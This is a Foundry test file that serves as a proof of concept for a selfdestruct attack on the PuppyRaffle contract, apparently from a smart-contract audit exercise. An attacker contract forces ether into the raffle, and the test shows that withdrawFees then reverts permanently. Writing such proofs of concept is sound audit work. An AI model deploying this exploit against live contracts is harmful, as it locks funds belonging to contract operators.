// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract Attacker {
    PuppyRaffle target;

    constructor(PuppyRaffle _target) {
        target = _target;
    }

    receive() external payable {}

    function attack() external {
        selfdestruct(payable(address(target)));
    }
}

contract TestSelfDestructAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    Attacker attacker;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );

        attacker = new Attacker(puppyRaffle);
    }

    function test_self_destruct_attack() public {
        // Setup contract with some fees to collect
        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        assertEq(uint256(puppyRaffle.totalFees()), 0.8 ether);

        // Fund attacker contract
        (bool success, ) = address(attacker).call{ value: 1 ether }("");
        assertTrue(success);

        // Call attack function
        attacker.attack();

        // Verify raffle contract's balance is larger than totalFees & withdraw fails
        assertEq(address(puppyRaffle).balance, 1.8 ether);
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
    }
}
